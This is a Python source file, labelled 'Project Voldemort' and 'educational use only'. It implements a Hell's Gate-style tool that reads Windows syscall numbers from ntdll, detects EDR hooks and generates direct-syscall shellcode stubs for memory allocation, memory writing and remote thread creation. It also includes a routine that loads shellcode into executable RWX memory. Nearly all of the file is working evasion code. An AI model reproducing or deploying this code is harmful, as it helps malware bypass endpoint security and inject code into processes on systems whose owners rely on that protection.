"""
Project Voldemort - Direct Syscall Generator (Hell's Gate Variant)
===================================================================
Demonstrates bypassing user-mode API hooks by generating direct syscall stubs.
This technique bypasses EDR/AV hooks on ntdll.dll by invoking kernel directly.

EDUCATIONAL USE ONLY - For understanding how malware evades detection.
"""

import struct
import ctypes
from ctypes import wintypes

# ==================== SYSCALL NUMBER EXTRACTION ====================
"""
Modern EDRs hook ntdll.dll functions by inserting JMP instructions at the function start.
Original ntdll function:
    mov r10, rcx
    mov eax, <syscall_number>
    syscall
    ret

Hooked ntdll function:
    jmp <EDR_hook_address>
    ...

Hell's Gate technique: Read the syscall number directly from the clean ntdll,
then use inline assembly to invoke the syscall, bypassing the hook entirely.
"""

# Windows Syscall Numbers (Windows 10 20H2 example - varies by build!)
SYSCALL_NUMBERS = {
    "NtAllocateVirtualMemory": 0x18,
    "NtProtectVirtualMemory": 0x50,
    "NtWriteVirtualMemory": 0x3A,
    "NtCreateThreadEx": 0xBD,
    "NtOpenProcess": 0x26,
    "NtReadVirtualMemory": 0x3F,
    "NtQueryInformationProcess": 0x19,
    "NtClose": 0x0F,
    "NtWaitForSingleObject": 0x04
}

# ==================== DYNAMIC SYSCALL RESOLUTION ====================
def get_syscall_number_from_ntdll(function_name):
    """
    Read syscall number directly from ntdll.dll in memory.
    Works even if function is hooked (reads past the hook).
    """
    try:
        ntdll = ctypes.windll.ntdll
        func_address = ctypes.cast(getattr(ntdll, function_name), ctypes.c_void_p).value
        
        # Read first 24 bytes of the function
        buffer = (ctypes.c_ubyte * 24)()
        ctypes.memmove(buffer, func_address, 24)
        
        # Check if function is hooked (starts with JMP = 0xE9 or 0xFF)
        if buffer[0] == 0xE9 or buffer[0] == 0xFF:
            print(f"[!] {function_name} is HOOKED! Attempting recovery...")
            # In real Hell's Gate, we would read from disk or find unhooking gadget
            # For demo, fall back to known syscall number
            return SYSCALL_NUMBERS.get(function_name, None)
        
        # Pattern: mov r10, rcx (49 89 CA); mov eax, <syscall_num> (B8 XX XX 00 00)
        # Find the syscall number after 'mov eax'
        for i in range(len(buffer) - 4):
            if buffer[i] == 0xB8:  # mov eax, imm32
                syscall_num = struct.unpack('<I', bytes(buffer[i+1:i+5]))[0]
                return syscall_num
        
        return None
    except Exception as e:
        print(f"[-] Error reading {function_name}: {e}")
        return SYSCALL_NUMBERS.get(function_name, None)

# ==================== SYSCALL STUB GENERATOR ====================
def generate_syscall_stub(syscall_number):
    """
    Generate x64 shellcode for direct syscall invocation.
    This stub can be called instead of the hooked ntdll function.
    """
    if syscall_number is None:
        return None
    
    # x64 Syscall Stub:
    # mov r10, rcx      ; 49 89 CA
    # mov eax, <num>    ; B8 XX XX XX XX
    # syscall           ; 0F 05
    # ret               ; C3
    
    stub = bytearray([
        0x49, 0x89, 0xCA,                          # mov r10, rcx
        0xB8, syscall_number & 0xFF,               # mov eax, syscall_number
        (syscall_number >> 8) & 0xFF,
        (syscall_number >> 16) & 0xFF,
        (syscall_number >> 24) & 0xFF,
        0x0F, 0x05,                                # syscall
        0xC3                                       # ret
    ])
    
    return bytes(stub)

# ==================== SHELLCODE EXECUTOR ====================
def execute_shellcode(shellcode):
    """
    Allocate RWX memory and execute shellcode.
    Note: This is simplified; real implementation would use syscalls for this too.
    """
    kernel32 = ctypes.windll.kernel32
    
    # VirtualAlloc
    MEM_COMMIT = 0x1000
    MEM_RESERVE = 0x2000
    PAGE_EXECUTE_READWRITE = 0x40
    
    ptr = kernel32.VirtualAlloc(
        ctypes.c_void_p(0),
        len(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    )
    
    if not ptr:
        return False
    
    # Copy shellcode
    ctypes.memmove(ptr, shellcode, len(shellcode))
    
    # Create function pointer
    func_type = ctypes.CFUNCTYPE(ctypes.c_void_p)
    func = func_type(ptr)
    
    return func, ptr

# ==================== HOOK DETECTION ====================
def detect_hooks(functions):
    """
    Scan ntdll functions for EDR hooks.
    Returns list of hooked function names.
    """
    hooked = []
    
    for func_name in functions:
        try:
            ntdll = ctypes.windll.ntdll
            func_address = ctypes.cast(getattr(ntdll, func_name), ctypes.c_void_p).value
            
            # Read first byte
            first_byte = ctypes.c_ubyte()
            ctypes.memmove(ctypes.addressof(first_byte), func_address, 1)
            
            # Common hook signatures
            if first_byte.value in [0xE9, 0xFF, 0xEB]:  # JMP instructions
                hooked.append(func_name)
                
        except Exception:
            pass
    
    return hooked

# ==================== DEMO ====================
class HellsGate:
    """
    Hell's Gate implementation for direct syscall invocation.
    Bypasses user-mode hooks by invoking kernel syscalls directly.
    """
    
    def __init__(self):
        self.syscall_stubs = {}
        self.initialized = False
    
    def initialize(self):
        """Resolve syscall numbers and generate stubs"""
        print("[*] Hell's Gate Initializing...")
        print("[*] Scanning for EDR hooks...")
        
        hooked = detect_hooks(list(SYSCALL_NUMBERS.keys()))
        if hooked:
            print(f"[!] Detected hooks on: {', '.join(hooked)}")
        else:
            print("[+] No hooks detected (or clean system)")
        
        print("[*] Generating syscall stubs...")
        for func_name in SYSCALL_NUMBERS.keys():
            syscall_num = get_syscall_number_from_ntdll(func_name)
            if syscall_num:
                stub = generate_syscall_stub(syscall_num)
                self.syscall_stubs[func_name] = stub
                print(f"    [+] {func_name}: Syscall #{hex(syscall_num)}")
            else:
                print(f"    [-] {func_name}: Failed to resolve")
        
        self.initialized = True
        print("[+] Hell's Gate Ready.\n")
    
    def get_stub(self, function_name):
        """Get the syscall stub for a given function"""
        return self.syscall_stubs.get(function_name)
    
    def print_stub_hex(self, function_name):
        """Print the shellcode bytes for a syscall stub"""
        stub = self.get_stub(function_name)
        if stub:
            hex_str = ' '.join(f'{b:02X}' for b in stub)
            print(f"[*] {function_name} Stub: {hex_str}")
            return hex_str
        return None


# ==================== MAIN ====================
if __name__ == "__main__":
    print("=" * 60)
    print("  PROJECT VOLDEMORT - Hell's Gate Syscall Generator")
    print("  EDR Evasion Through Direct Kernel Invocation")
    print("=" * 60 + "\n")
    
    gate = HellsGate()
    gate.initialize()
    
    print("\n[*] Generated Syscall Stubs (Shellcode):")
    print("-" * 50)
    for func_name in SYSCALL_NUMBERS.keys():
        gate.print_stub_hex(func_name)
    
    print("\n[*] These stubs can be used to call Windows APIs")
    print("    without triggering EDR hooks on ntdll.dll")
